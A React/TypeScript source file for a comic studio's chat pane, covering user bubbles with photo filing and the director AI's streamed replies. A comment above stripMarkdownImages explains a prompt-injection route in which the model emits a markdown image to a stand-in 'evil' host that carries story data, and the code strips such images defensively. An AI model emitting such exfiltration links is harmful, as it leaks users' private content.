// Conversation messages: the user's bubbles (right, with attachment thumbnails) and the
// director's replies (left, avatar mark, markdown text that streams with a caret, then its
// live cards, then its next steps under the latest reply: one main, one quiet, priced when they
// cost, run directly when they can be, so a tap rarely costs a director call).
//
// Sent photos say where they went: "→ MAYA" (found by path on the cast, places or style), or —
// when nobody filed them yet — "Who's in this photo? · Assign", which opens the quick-assign
// menu and files it right away (`ref_add`, or `ref_transfer` out of the inbox): free software
// work, undoable, no director call (refs.md §7.2).
//
// PROGRAM3 SETTLE-UI:
//   - Settled cards (lead decision D3, CHANGED): with a settle index from the pane (SETTLED_CARDS on for this viewer),
//     a card the chat has moved past is its one-line SettledCard (CardRenderer), and consecutive settled rows stack
//     4 px apart instead of the reply's 12 px, so a long history reads like a compact log. A gate's own breakdown
//     folds into the gate's line and takes no room; so does a question the chat moved past with nothing chosen, and
//     looks nobody picked (Q-SETTLE, settle.ts isHiddenSettle) — a reply that was only that question leaves nothing.
//     The user bubble's Assign is offered on the latest message only; an older unfiled photo reads "Not filed yet".
//   - Fresh-only entrance (MO-2; styles.md M3 with C17, the server-clock rule): a message rises in only when its
//     server `at` is newer than the newest `at` present when the pane first rendered this doc (a module-level map),
//     or when it streams in now; the first 12 blocks of a fresh reply stagger. Stored messages render static, and a
//     message that already rose in never rises again (a remount, the committed copy of the bubble just sent).
//   - Memoised rows (PF-7a; perf.md F9): the pane renders UserMessageRow / AssistantMessageRow (React.memo) with a
//     controller kept by identity while only the streaming drafts change (useRowStudio), so a token delta re-renders
//     only the row it streams into.

import React, { useContext, useEffect, useLayoutEffect, useMemo, useRef, useState, useSyncExternalStore } from 'react';
import { AlertCircle, Feather, FileText, ImageOff, Pencil, RotateCcw, UserRound, X } from 'lucide-react';
import { newId, refInboxOf, getRender, resolveCharacter, type AssetRef, type Card, type ComicDoc, type Msg, type NextStep, type RefAsset, type RefOwner } from '../../../shared/comic/doc';
import { isHiddenSettle, settleOf, type CardSettle, type SettleIndex } from '../../../shared/comic/settle';
import type { DocOp } from '../../../shared/comic/ops';
import type { AttachmentTarget } from '../../../shared/comic/events';
import { findRefOwners } from '../../../shared/comic/refs';
import { ChatMarkdown } from '../../chat/ChatMarkdown';
import { AdaptiveSheet } from '../mobile/sheets/AdaptiveSheet';
import { AssignMenu, targetLabel } from './AssignMenu';
import type { PendingAttachment } from '../types';
import type { ComicStudioController } from '../useStudio';
import { CARD_TYPES, CardRenderer } from './cards/CardRenderer';
import { tileSources, type IsUnsignable, type TileSources } from './cards/renderTile';
import { registeredCard } from '../features';
import { NextStepChips, chipsFor } from './cards/NextStepChips';
import { MEASURE, isPictureCard } from './measure';
import { ReplyRating } from './ReplyRating';
import { getRating, ratingKey, subscribeRatings } from './replyRatingMemory';
import { ReadReplyAloud, replyReadingOf } from '../../chat/ReadReplyAloud';
import { ReceiptRow } from './ReceiptRow';
import { receiptShows } from '../../../shared/comic/receipt';
import { ART_PLACEHOLDER, DENSITY, FOCUS_RING, INK_TILE, RADIUS_CONTROL, RISE_IN, STATUS_EDGE, TONE_TEXT } from '../../chat/studioDesign';
import { cx } from './ui';
import { Button } from '../../ds/Button';
import { Collapse } from '../../ds/Collapse';
import { readBackOf, shapeReply, shownFor, sourceTailOf } from '../../../shared/comic/voice';
import { chipPolicy, isBlockingCard, isKeepStep, isReadToMeStep, opensPages, stepsOnceDecided, voiceChips } from '../../../shared/comic/chipPolicy';
import { hidesOnScreen } from '../../../shared/comic/replyShape';
import { keepTake, useTakeKept } from './keptTakes';
import { useHasVoice } from '../../../services/speech';
import { useVoice } from '../voice/useVoice';
// Where these rows render, for the DOM ids they build from a message id: '' in the chat pane, 'sheet-' in the phone's ask
// sheet (dr-dock).
import { MessageIdScope } from './messageIdScope';

const CLAMP_CHARS = 700;
const CLAMP_LINES = 12;

export const DirectorMark: React.FC<{ className?: string }> = ({ className }) => (
  <span
    aria-hidden
    className={cx(
      `grid h-7 w-7 shrink-0 place-items-center rounded-full ${INK_TILE}`,
      className
    )}
  >
    <Feather className="h-3.5 w-3.5" />
  </span>
);

/**
 * The Director's mark beside a reply, hung in the margin left of the words so the words, the cards and the message box
 * keep one left edge. Only where the pane has that margin: in a narrow column a reply needs no mark (yours are the
 * bubbles on the right), and the words get the room.
 */
export const GutterMark: React.FC = () => (
  <div aria-hidden className={cx(MEASURE, 'pointer-events-none absolute inset-x-0 top-0 hidden [@container(min-width:56rem)]:block')}>
    <DirectorMark className="absolute right-full top-0 mr-3" />
  </div>
);

const isLong = (text: string) => text.length > CLAMP_CHARS || text.split('\n').length > CLAMP_LINES;

// Director replies render through ChatMarkdown, whose sanitizer keeps remote `<img src>`
// and the SPA ships no CSP. Because the director's context carries the user's private
// premise, cast and notes (some derived from attached/pasted text), an injected instruction
// could make it emit `![](https://evil/x?d=<story data>)` — which the browser fetches with
// zero clicks the moment the delta streams in, leaking the story. The director speaks in
// plain sentences and shows visuals through cards, so it never needs markdown images:
// strip image markup down to its alt text before rendering. (ChatMarkdown is shared with
// the main chat, which does use thumbnails, so the stripping stays local to the director.)
const stripMarkdownImages = (text: string): string =>
  text
    .replace(/!\[([^\]]*)\]\([^)]*\)/g, '$1') // inline  ![alt](url)
    .replace(/!\[([^\]]*)\]\[[^\]]*\]/g, '$1') // reference  ![alt][id]
    .replace(/!\[([^\]]*)\]/g, '$1'); // shortcut  ![alt]

// ── Photo owners ─────────────────────────────────────────────────────────────

/** Where a sent photo lives now (cast, places, style — not the inbox), as short words: "MAYA", "Look". */
export const photoOwnerLabel = (doc: ComicDoc | null | undefined, path: string): string | null => {
  if (!doc || !path) return null;
  const owners = findRefOwners(doc, path).filter((o) => o.kind !== 'inbox');
  if (!owners.length) return null;
  const first = targetLabel(doc, owners[0]);
  if (!first) return null;
  return owners.length > 1 ? `${first} +${owners.length - 1}` : first;
};

/**
 * The ops that file sent photos under a quick-assign choice: a new character is created once
 * (an existing one with that name is reused), then each photo is added to the owner — or moved out
 * of the inbox when it is still there. Capacity is checked by the menu (full owners are disabled)
 * and again by the server.
 */
export const assignPhotoOps = (doc: ComicDoc, photos: AssetRef[], target: AttachmentTarget): { ops: DocOp[]; owner: RefOwner | null } => {
  if (!target || target.kind === 'inbox' || !photos.length) return { ops: [], owner: null };
  const ops: DocOp[] = [];
  let owner: RefOwner;
  if (target.kind === 'new_character') {
    const name = target.name.replace(/\s+/g, ' ').trim().slice(0, 80);
    if (!name) return { ops: [], owner: null };
    const existing = resolveCharacter(doc, name);
    if (existing) owner = { kind: 'character', id: existing.id };
    else {
      const id = newId('c');
      ops.push({ op: 'character', id, patch: { name, tier: doc.cast.some((c) => c.tier === 'lead') ? 'support' : 'lead', look: { summary: '' } } });
      owner = { kind: 'character', id };
    }
  } else owner = target;
  const inbox = new Set(refInboxOf(doc).map((r) => r.path));
  for (const p of photos) {
    if (!p?.path) continue;
    if (inbox.has(p.path)) ops.push({ op: 'ref_transfer', from: { kind: 'inbox' }, to: owner, path: p.path });
    else {
      // Only what the client may say: the server rebuilds the ref from where the path already lives.
      const ref: RefAsset = { path: p.path, source: p.source || 'upload', at: p.at || Date.now(), ...(p.w ? { w: p.w } : {}), ...(p.h ? { h: p.h } : {}) };
      ops.push({ op: 'ref_add', owner, ref });
    }
  }
  return { ops, owner };
};

// ── Fresh-only entrance (MO-2) ───────────────────────────────────────────────

interface EntranceBook {
  /** The newest server `at` in the conversation when the pane first rendered this doc. */
  baseline: number;
  /** Messages that already rose in (by id): a remount never replays them. */
  shown: Set<string>;
  /** The words of this tab's bubble that just rose in while sending: its committed copy arrives without a second rise. */
  sent: string | null;
}

const entranceBooks = new Map<string, EntranceBook>();

const newestAt = (conversation: readonly Msg[] | null | undefined): number => {
  let n = 0;
  for (const m of conversation || []) if (typeof m?.at === 'number' && Number.isFinite(m.at) && m.at > n) n = m.at;
  return n;
};

const sameWords = (a: string | null | undefined, b: string | null | undefined): boolean =>
  (a || '').replace(/\s+/g, ' ').trim() === (b || '').replace(/\s+/g, ' ').trim();

/**
 * Record, once per doc, the newest server `at` the pane sees on its first render (C17: both sides on the server
 * clock, so a device clock that is off changes nothing). Every message at or before it is history and renders static.
 * Idempotent: later calls for the same doc keep the first baseline.
 */
export const seedEntrances = (docKey: string | null | undefined, conversation: readonly Msg[] | null | undefined): void => {
  if (!docKey || entranceBooks.has(docKey)) return;
  entranceBooks.set(docKey, { baseline: newestAt(conversation), shown: new Set(), sent: null });
};

/** Tests only: forget every doc's entrance baseline. */
export const __resetEntrances = (): void => entranceBooks.clear();

/** What a row is: a committed message, this tab's bubble on its way, or a reply streaming before it is committed. */
export type EntranceKind = 'committed' | 'pending' | 'draft';

const entranceFor = (docKey: string | null | undefined, msg: Pick<Msg, 'id' | 'at' | 'role' | 'text'>, kind: EntranceKind): boolean => {
  const book = docKey ? entranceBooks.get(docKey) : undefined;
  if (!book || !msg?.id || book.shown.has(msg.id)) return false;
  if (kind !== 'committed') return true;
  if (!(typeof msg.at === 'number' && msg.at > book.baseline)) return false;
  // The committed copy of the bubble that already rose in while sending: it is the same words, so it does not rise twice.
  return !(msg.role === 'user' && book.sent !== null && sameWords(book.sent, msg.text));
};

/**
 * Whether this row rises in. Decided once when the row mounts (so the class stays for the whole animation, however
 * often the row re-renders) and recorded after it mounts, so the same message never rises again.
 */
export const useFreshEntrance = (docKey: string | null | undefined, msg: Pick<Msg, 'id' | 'at' | 'role' | 'text'>, kind: EntranceKind = 'committed'): boolean => {
  const [fresh] = useState(() => entranceFor(docKey, msg, kind));
  useEffect(() => {
    const book = docKey ? entranceBooks.get(docKey) : undefined;
    if (!book || !msg?.id) return;
    if (fresh) book.shown.add(msg.id);
    if (kind === 'pending' && msg.role === 'user') book.sent = msg.text || '';
    else if (kind === 'committed' && msg.role === 'user' && book.sent !== null && sameWords(book.sent, msg.text)) book.sent = null;
    // The decision is per mount: only the first commit records it.
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, []);
  return fresh;
};

// ── Memoised rows (PF-7a) ────────────────────────────────────────────────────

const sameControllerExceptDrafts = (a: ComicStudioController, b: ComicStudioController): boolean => {
  if (a === b) return true;
  const ka = Object.keys(a) as (keyof ComicStudioController)[];
  const kb = Object.keys(b);
  if (ka.length !== kb.length) return false;
  for (const k of ka) {
    if (k === 'drafts') continue;
    if (!Object.prototype.hasOwnProperty.call(b, k) || !Object.is(a[k], b[k])) return false;
  }
  return true;
};

/**
 * The controller as the message rows see it: the same object while only `drafts` changed (one token delta), a new
 * one as soon as anything a row can read changes. Rows never read `drafts` (the pane hands each its own draft), so a
 * kept controller is never stale for them.
 */
export const useRowStudio = (studio: ComicStudioController): ComicStudioController => {
  const kept = useRef(studio);
  if (!sameControllerExceptDrafts(kept.current, studio)) kept.current = studio;
  return kept.current;
};

// ── User ─────────────────────────────────────────────────────────────────────

export interface UserBubbleProps {
  text: string;
  attachments?: Array<AssetRef | PendingAttachment>;
  urlFor: (asset?: AssetRef | string | null, opts?: { width?: number }) => string | undefined;
  status?: 'sending' | 'failed';
  error?: string;
  onRetry?: () => void;
  onEdit?: () => void;
  onDismiss?: () => void;
  /** Lets sent photos show where they went and be assigned (the committed message only). */
  studio?: Pick<ComicStudioController, 'doc' | 'patch'> & Partial<Pick<ComicStudioController, 'isUnsignable'>>;
  /**
   * Settled cards (SETTLE-UI): false on every user message but the latest — an unfiled photo there reads "Not filed
   * yet" with no Assign menu. Absent: Assign is offered (today's behaviour).
   */
  latest?: boolean;
  /** Rises in (MO-2: a fresh message). Absent: static. */
  fresh?: boolean;
}

const isPending = (a: AssetRef | PendingAttachment): a is PendingAttachment => 'dataUrl' in a;
/**
 * A photo in the bubble is a 64 px tile (PF-2 #1): a sent one goes through tileSources (its ≤ 480w variant, never the
 * full original while that is signed; `unavailable` once the signer gave up on it); one still uploading is its data URL.
 */
const attachmentSrc = (a: AssetRef | PendingAttachment, urlFor: UserBubbleProps['urlFor'], isUnsignable?: IsUnsignable): TileSources =>
  isPending(a) ? { url: a.dataUrl, heavy: false } : tileSources(urlFor, a, '64px', isUnsignable);

export const UserBubble: React.FC<UserBubbleProps> = ({ text, attachments = [], urlFor, status, error, onRetry, onEdit, onDismiss, studio, latest, fresh }) => {
  const [expanded, setExpanded] = useState(false);
  const long = isLong(text);
  const doc = studio?.doc || null;
  // An older message's photos are history: where they went, or "Not filed yet" — the menu lives on the latest only.
  const canAssign = latest !== false;
  // Which photos the assign menu is for (indexes into `attachments`), and what it is anchored to.
  const [assigning, setAssigning] = useState<number[] | null>(null);
  const anchorRef = useRef<HTMLElement | null>(null);
  const sent = attachments.filter((a): a is AssetRef => !isPending(a) && !!a.path);
  const unassigned = doc && canAssign ? attachments.map((a, i) => (!isPending(a) && a.path && !photoOwnerLabel(doc, a.path) ? i : -1)).filter((i) => i >= 0) : [];
  const assign = (target: AttachmentTarget) => {
    const picked = (assigning || []).map((i) => attachments[i]).filter((a): a is AssetRef => !!a && !isPending(a));
    setAssigning(null);
    if (!doc || !studio || !target) return;
    const { ops } = assignPhotoOps(doc, picked, target);
    if (!ops.length) return;
    const who = (targetLabel(doc, target) || 'the story').replace(/^New: /, '');
    const label = `file ${picked.length === 1 ? 'a photo' : `${picked.length} photos`} under ${who}`;
    // A new character is saved first: the server checks each photo against the comic as it is, so
    // the photos follow once the character exists (two small free edits instead of one refused one).
    const create = ops.filter((o) => o.op === 'character');
    const files = ops.filter((o) => o.op !== 'character');
    void (async () => {
      if (create.length) await studio.patch(create, { label: `add ${who}` });
      if (files.length) await studio.patch(files, { label });
    })();
  };
  return (
    <div className={cx(MEASURE, 'flex flex-col items-end gap-1.5 pl-10', fresh && RISE_IN)} data-role="user">
      {attachments.length > 0 && (
        <div className="flex flex-wrap justify-end gap-1.5">
          {attachments.map((a, i) => {
            if (isPending(a) && !a.mimeType.startsWith('image/')) {
              return (
                <span key={i} className="inline-flex h-10 max-w-[200px] items-center gap-2 rounded-xl border border-[var(--ds-hairline)] bg-[var(--ds-surface-soft)] px-2.5 text-[12px] text-[var(--ds-ink)]">
                  <FileText className="h-4 w-4 shrink-0 text-[var(--ds-accent)]" aria-hidden />
                  <span className="truncate">{a.name}</span>
                </span>
              );
            }
            const src = attachmentSrc(a, urlFor, studio?.isUnsignable);
            const name = isPending(a) ? a.name : `Photo ${i + 1}`;
            const img = src.url ? (
              <img
                src={src.url}
                srcSet={src.srcSet}
                sizes={src.srcSet ? src.sizes : undefined}
                alt={name}
                loading="lazy"
                decoding="async"
                className={cx('h-16 w-16 rounded-xl border border-[var(--ds-hairline)] object-cover', ART_PLACEHOLDER)}
                {...(src.heavy ? { 'data-heavy-img': '' } : {})}
              />
            ) : src.unavailable ? (
              <span className="grid h-16 w-16 place-items-center rounded-xl border border-[var(--ds-hairline)] bg-[var(--ds-surface-soft)] text-[var(--ds-muted)]" role="img" aria-label={`${name}: preview unavailable`}>
                <ImageOff className="h-4 w-4" aria-hidden />
              </span>
            ) : (
              <span className="studio-shimmer block h-16 w-16 rounded-xl" aria-label="Loading attachment" />
            );
            if (!doc || isPending(a) || !a.path) return <span key={i}>{img}</span>;
            const owner = photoOwnerLabel(doc, a.path);
            return (
              <span key={i} className="flex w-16 flex-col items-center gap-0.5" data-photo-owner={owner || 'unassigned'}>
                {owner || !canAssign ? (
                  img
                ) : (
                  <button
                    type="button"
                    onClick={(e) => {
                      anchorRef.current = e.currentTarget;
                      setAssigning([i]);
                    }}
                    aria-haspopup="menu"
                    aria-label={`${name} is unassigned. Assign it`}
                    className={`block rounded-xl ${FOCUS_RING}`}
                  >
                    {img}
                  </button>
                )}
                <span className={cx('block w-16 truncate text-center text-[10.5px] leading-tight', owner ? 'font-semibold text-[var(--ds-ink)]' : 'text-[var(--ds-muted)]')} title={owner ? `Filed under ${owner}` : 'Not filed yet'}>
                  {owner ? `→ ${owner}` : canAssign ? 'Unassigned' : 'Not filed yet'}
                </span>
              </span>
            );
          })}
        </div>
      )}
      {doc && sent.length > 0 && unassigned.length > 0 && (
        // The client side of "Who's in these photos?": never leave a photo silently unfiled.
        <button
          type="button"
          onClick={(e) => {
            anchorRef.current = e.currentTarget;
            setAssigning(unassigned);
          }}
          aria-haspopup="menu"
          className={`inline-flex min-h-[28px] max-w-full items-center gap-1.5 rounded-full border border-[var(--ds-hairline)] bg-[var(--ds-surface-soft)] px-2.5 text-[12px] text-[var(--ds-ink)] transition-colors duration-[var(--ds-motion-medium)] hover:bg-[var(--ds-hover)] ${FOCUS_RING} coarse:min-h-[44px] coarse:px-3.5`}
        >
          <UserRound className="h-3.5 w-3.5 shrink-0 text-[var(--ds-accent)]" aria-hidden />
          <span className="min-w-0 truncate">
            Unassigned · <span className="font-semibold text-[var(--ds-accent)]">{unassigned.length === 1 ? 'Assign' : `Assign ${unassigned.length}`}</span>
          </span>
        </button>
      )}
      {doc && assigning && (
        <AdaptiveSheet
          open
          onClose={() => setAssigning(null)}
          label={assigning.length === 1 ? 'Who’s in this photo?' : 'Who’s in these photos?'}
          title={assigning.length === 1 ? 'Who’s in this photo?' : 'Who’s in these photos?'}
          anchorRef={anchorRef}
          placement="below"
          align="end"
          className="w-[min(18rem,calc(100vw-24px))] py-1"
        >
          <AssignMenu doc={doc} count={assigning.length} onPick={assign} />
        </AdaptiveSheet>
      )}
      {text && (
        <div
          className={cx(
            'max-w-full rounded-2xl rounded-br-md border bg-[var(--ds-raised)] px-3.5 py-2.5 text-[14px] leading-relaxed text-[var(--ds-ink)] shadow-[0_1px_2px_rgba(0,0,0,0.04)]',
            status === 'sending' && 'opacity-80',
            status === 'failed' ? STATUS_EDGE.error : 'border-[var(--ds-hairline-soft)]'
          )}
        >
          <p className={cx('whitespace-pre-wrap break-words', long && !expanded && 'line-clamp-[10]')}>{text}</p>
          {long && (
            <button
              type="button"
              onClick={() => setExpanded((v) => !v)}
              className="tap-target mt-1 text-[12px] font-medium text-[var(--ds-accent)] hover:underline"
              aria-expanded={expanded}
            >
              {expanded ? 'Show less' : 'Show all'}
            </button>
          )}
        </div>
      )}
      {status === 'failed' && (
        // Reason on its own line, actions together under it — never a lone ✕ wrapping onto a row.
        <div role="alert" className="flex max-w-full flex-col items-end gap-1 text-[12px]">
          <span className={cx('inline-flex max-w-[92%] items-start gap-1 text-right', TONE_TEXT.danger)}>
            <AlertCircle className="mt-px h-3.5 w-3.5 shrink-0" aria-hidden />
            Not sent{error ? `. ${error}` : ''}
          </span>
          {(onRetry || onEdit || onDismiss) && (
            <span className="inline-flex items-center gap-1">
              {onRetry && (
                <button type="button" onClick={onRetry} className="tap-target inline-flex items-center gap-1 rounded-full px-2 py-0.5 font-semibold text-[var(--ds-ink)] hover:bg-[var(--ds-hover)]">
                  <RotateCcw className="h-3 w-3" aria-hidden /> Retry
                </button>
              )}
              {onEdit && (
                <button type="button" onClick={onEdit} className="tap-target inline-flex items-center gap-1 rounded-full px-2 py-0.5 font-medium text-[var(--ds-muted)] hover:bg-[var(--ds-hover)] hover:text-[var(--ds-ink)]">
                  <Pencil className="h-3 w-3" aria-hidden /> Edit
                </button>
              )}
              {onDismiss && (
                <button
                  type="button"
                  onClick={onDismiss}
                  aria-label="Discard message"
                  className="tap-target inline-flex items-center gap-1 rounded-full px-2 py-0.5 font-medium text-[var(--ds-muted)] hover:bg-[var(--ds-hover)] hover:text-[var(--ds-ink)]"
                >
                  <X className="h-3 w-3" aria-hidden /> Discard
                </button>
              )}
            </span>
          )}
        </div>
      )}
    </div>
  );
};

// ── Assistant ────────────────────────────────────────────────────────────────

export interface AssistantMessageProps {
  msg: Msg;
  /** Streaming text (longer than the committed text). */
  draft?: string;
  /** Show the blinking caret (a director turn is streaming into this message). */
  streaming?: boolean;
  /** Show next-step chips (latest reply, nothing after it, not busy). */
  showSuggestions?: boolean;
  studio: ComicStudioController;
  /**
   * Settled cards (SETTLE-UI): the pane's settle index (shared/comic/settle.ts buildSettleIndex), present only while
   * SETTLED_CARDS is on for this viewer. A card it reads as settled renders as its one line; absent, every card is live.
   */
  settles?: SettleIndex;
  /** Rises in (MO-2: a fresh reply): its first 12 blocks stagger. Absent: static. */
  fresh?: boolean;
  /**
   * The Director's answer to something the person sent (replyRating.ts rateableReplyIds) carries the thumbs: 'latest'
   * always shows them, 'older' shows them on hover or focus where a pointer can hover. Absent: no rating.
   */
  rating?: 'latest' | 'older';
  /**
   * A newer answer is in the chat: Listen and the thumbs step back. A pointer that can hover brings them up; a finger
   * finds them on the newest answer, and on this one while it is read aloud or once it is rated.
   */
  older?: boolean;
}

export const StreamingCaret: React.FC = () => (
  <span aria-hidden className="ml-0.5 inline-block h-[1.05em] w-[2px] translate-y-[2px] animate-pulse rounded-full bg-[var(--ds-accent)] align-baseline motion-reduce:animate-none" />
);


/** The cards of a reply this client can render (known types, or a registered feature card). */
const knownCards = (msg: Msg): Card[] =>
  (Array.isArray(msg.cards) ? msg.cards : []).filter((c) => !!c && typeof c.type === 'string' && (CARD_TYPES.includes(c.type) || !!registeredCard(c.type)));

/**
 * A reply that renders nothing at all (Q-SETTLE): no words, not streaming, no chips, no work receipt, and every card it
 * has is a settled card that shows nothing (a question the chat moved past with nothing chosen, looks nobody picked, a
 * gate's own breakdown). A reply that changed the comic before it asked keeps its row for the receipt, so the changes
 * and their Undo never vanish with the question (work-receipts.md). Pure, so the pane can leave the row out entirely
 * (no empty offscreen wrapper holding room) and the row agrees with it.
 */
export const assistantRowEmpty = (
  msg: Msg,
  opts: { draft?: string; streaming?: boolean; settles?: SettleIndex; showSuggestions?: boolean; doc?: ComicDoc | null }
): boolean => {
  if (msg.role !== 'assistant' || opts.streaming || !opts.settles) return false;
  if (stripMarkdownImages(opts.draft ?? msg.text ?? '')) return false;
  if (receiptShows(msg.receipt)) return false;
  const known = knownCards(msg);
  if (!known.length || !known.every((c) => typeof c.id === 'string' && isHiddenSettle(c, settleOf(opts.settles!, msg, c)))) return false;
  return !(opts.showSuggestions && chipsFor(msg, opts.doc ?? null, { fallback: true }).length > 0);
};

/**
 * What a reply shows and what waits behind More (simple-creation.md § More). A committed reply carries its own split
 * (Msg.more); a reply still streaming folds the same way the server will (shapeReply after the voice's shown count),
 * so the words never jump when it lands. The read-back that opens a reply to dictated words (any of its leads,
 * readBackOf) and a side answer's closing "Source:" line sit outside the fold on both sides, so neither counts.
 */
export const foldReply = (text: string, more: string | undefined, opts: { streaming?: boolean; shown: number }): { text: string; more: string } => {
  const committedMore = typeof more === 'string' ? more.trim() : '';
  if (committedMore || !opts.streaming) return { text, more: committedMore };
  const heard = readBackOf(text);
  const tail = sourceTailOf(text.slice(heard.length));
  const shaped = shapeReply(tail.body, opts.shown);
  if (!shaped.more) return { text, more: '' };
  return { text: `${heard}${shaped.text}${tail.source ? `\n\nSource: ${tail.source}` : ''}`, more: shaped.more };
};

/**
 * More (simple-creation.md): the rest of a long reply. On a phone a 44 px row that swaps for the words; on a tablet or a
 * desktop a quiet link that opens them inline (Collapse: rises in, at once under reduced motion). Ink only: a price is
 * never folded, but the shown words may hold one, so nothing here takes a colour.
 */
export const ReplyMore: React.FC<{ id: string; text: string; phone: boolean }> = ({ id, text, phone }) => {
  const [open, setOpen] = useState(false);
  // On a phone the More row is swapped for the words: focus moves to them (a keyboard or screen reader would otherwise
  // be left on a button that no longer exists, back at the top of the page).
  const wordsRef = useRef<HTMLDivElement>(null);
  const movedFocus = useRef(false);
  useEffect(() => {
    if (!phone || !open || movedFocus.current) return;
    movedFocus.current = true;
    wordsRef.current?.focus({ preventScroll: true });
  }, [phone, open]);
  const body = (
    <div
      ref={wordsRef}
      id={phone ? id : undefined}
      tabIndex={phone ? -1 : undefined}
      className={cx('min-w-0 text-[14px] leading-relaxed text-[var(--ds-ink)] [overflow-wrap:anywhere] outline-none', phone && RISE_IN)}
      data-reply-more=""
    >
      <ChatMarkdown text={text} className="comicstudio-md" />
    </div>
  );
  if (phone) {
    return open ? (
      body
    ) : (
      <button
        type="button"
        onClick={() => setOpen(true)}
        aria-expanded={false}
        className={cx(
          'flex w-full items-center justify-start rounded-[var(--ds-radius-control)] px-1 text-[13.5px] font-medium text-[var(--ds-ink)] hover:bg-[var(--ds-hover)]',
          DENSITY.touch,
          FOCUS_RING
        )}
      >
        More
      </button>
    );
  }
  return (
    <div className="min-w-0">
      <Collapse open={open} id={id}>
        <div className={RISE_IN}>{body}</div>
      </Collapse>
      <Button
        size="sm"
        variant="ghost"
        className={cx('-ms-2 text-[var(--ds-muted)]', DENSITY.coarse)}
        aria-expanded={open}
        aria-controls={open ? id : undefined}
        onClick={() => setOpen((o) => !o)}
      >
        {open ? 'Less' : 'More'}
      </Button>
    </div>
  );
};

/** Listen under a reply: a quiet ink word like the rating's links (24 px with a mouse, 44 px on touch). */
const LISTEN_BUTTON = cx(
  'inline-flex min-h-6 items-center gap-1 px-1.5 font-medium text-[var(--ds-muted)] hover:text-[var(--ds-ink)] data-[reading]:text-[var(--ds-ink)]',
  RADIUS_CONTROL,
  DENSITY.coarse,
  FOCUS_RING
);
/**
 * The young and simple voices' Listen (KID-5): first under the reply, and big for small fingers — a 48 px target on
 * every pointer, 14 px words and 16 px icons, ink with a hairline edge (no hue: it spends nothing).
 */
const LISTEN_FIRST_BUTTON = cx(
  'inline-flex min-h-12 min-w-12 items-center justify-center gap-1.5 border border-[var(--ds-hairline)] px-4 text-[14px] font-medium text-[var(--ds-ink)] hover:bg-[var(--ds-hover)] data-[reading]:bg-[var(--ds-hover)] [&_svg]:size-4',
  RADIUS_CONTROL,
  FOCUS_RING
);
/** An older reply's actions wait for hover or focus where a pointer can hover (ReplyRating's quiet state). */
const REPLY_QUIET =
  'transition-opacity duration-[var(--ds-motion-medium)] ease-[var(--ds-ease)] motion-reduce:transition-none can-hover:opacity-0 can-hover:group-hover/reply:opacity-100 can-hover:group-focus-within/reply:opacity-100';
/** No finger can hover: there an older reply's actions are gone. */
const NOT_ON_TOUCH = 'coarse:hidden';

/** The reply was being read aloud when it grew older, and still is (ReadReplyAloud marks its button while it speaks). */
const useStillRead = (row: React.RefObject<HTMLElement | null>, older: boolean): boolean => {
  const [read, setRead] = useState(false);
  useLayoutEffect(() => {
    const el = row.current;
    const speaks = () => !!el?.querySelector('[data-reading]');
    if (!older || !el || !speaks()) return;
    setRead(true);
    const seen = new MutationObserver(() => {
      if (speaks()) return;
      seen.disconnect();
      setRead(false);
    });
    seen.observe(el, { subtree: true, childList: true, attributes: true, attributeFilter: ['data-reading'] });
    return () => seen.disconnect();
  }, [row, older]);
  return older && read;
};

/** The person rated this reply on this visit, also once they took it back: the thumbs never go from under the finger. */
const useRated = (key: string): boolean => {
  const rated = useSyncExternalStore(subscribeRatings, () => getRating(key).status !== 'idle', () => false);
  const ever = useRef(rated);
  if (rated) ever.current = true;
  return ever.current;
};

/**
 * What "Your book" already does: it shows the pages, and once everything is drawn its one button is Read it. The reply
 * under it offers neither again.
 */
const onBookCard = (step: NextStep, doc: ComicDoc | null | undefined): boolean =>
  (step.client?.type === 'open_tab' && step.client.tab === 'pages') ||
  ((step.client?.type === 'open_reader' && !step.client.readAloud) || (step.client?.type === 'open_tab' && step.client.tab === 'read')) && !!doc && doc.pages.length > 0 && [...doc.pages, doc.cover].every((p) => p.render.status === 'ready');

/**
 * The one picture a reply drew again, while its chips ask "Keep it" about it: the file it asks about and, after an edit,
 * the one Go back brings back. null for every other reply.
 */
const takeInQuestion = (msg: Msg, doc: ComicDoc | null | undefined): { path: string; earlier?: string } | null => {
  const at = msg.nextSteps?.findIndex(isKeepStep) ?? -1;
  if (!doc || at < 0) return null;
  const change = msg.cards?.find((c) => c.type === 'change');
  if (change?.type === 'change') return { path: change.path, earlier: change.parentPath };
  const run = msg.cards?.find((c) => c.type === 'renders');
  const target = run?.type === 'renders' && run.targets?.length === 1 ? run.targets[0] : undefined;
  const path = target ? getRender(doc, target)?.asset?.path : undefined;
  if (!path) return null;
  const back = msg.nextSteps?.[at + 1]?.action;
  return { path, ...(back?.type === 'restore_render' ? { earlier: back.path } : {}) };
};

/** The file now shown where that picture is (null once its page is gone). */
const currentPathOf = (msg: Msg, doc: ComicDoc): string | null => {
  const change = msg.cards?.find((c) => c.type === 'change');
  if (change?.type === 'change') return doc.pages.find((p) => p.id === change.pageId)?.render.asset?.path ?? null;
  const run = msg.cards?.find((c) => c.type === 'renders');
  const target = run?.type === 'renders' ? run.targets?.[0] : undefined;
  return (target && getRender(doc, target)?.asset?.path) || null;
};

/** How many messages the person has sent. */
const userTurns = (doc: ComicDoc | null | undefined): number => (doc?.conversation ?? []).filter((m) => m.role === 'user').length;

/** The next steps a translation card already carries as its own buttons (Review, Publish): never said twice. */
const onTranslationCard = (step: NextStep): boolean => step.client?.type === 'open_share' || (step.client?.type === 'open_tab' && step.client.tab === 'languages');

export const AssistantMessage: React.FC<AssistantMessageProps> = ({ msg, draft, streaming, showSuggestions, studio, settles, fresh, rating, older: outdated }) => {
  const sv = useVoice(studio);
  const row = useRef<HTMLDivElement>(null);
  const older = !!outdated || rating === 'older';
  const stillRead = useStillRead(row, older);
  const rated = useRated(ratingKey(studio.doc?.id, msg.id));
  /** Listen and the thumbs stand back on this reply; `gone`: a finger does not find them here at all. */
  const quiet = older && !stillRead;
  const gone = quiet && !rated;
  const idScope = useContext(MessageIdScope);
  const full = stripMarkdownImages(draft ?? msg.text ?? '');
  // The first answer of a comic retells the story: it folds later, exactly as the server will (voice.ts shownFor).
  const landing = streaming || draft !== undefined;
  const folded = foldReply(full, msg.more ? stripMarkdownImages(msg.more) : undefined, { streaming: landing, shown: landing ? shownFor(sv.profile, userTurns(studio.doc)) : sv.profile.shown });
  const text = folded.text;
  const cards = Array.isArray(msg.cards) ? msg.cards : [];
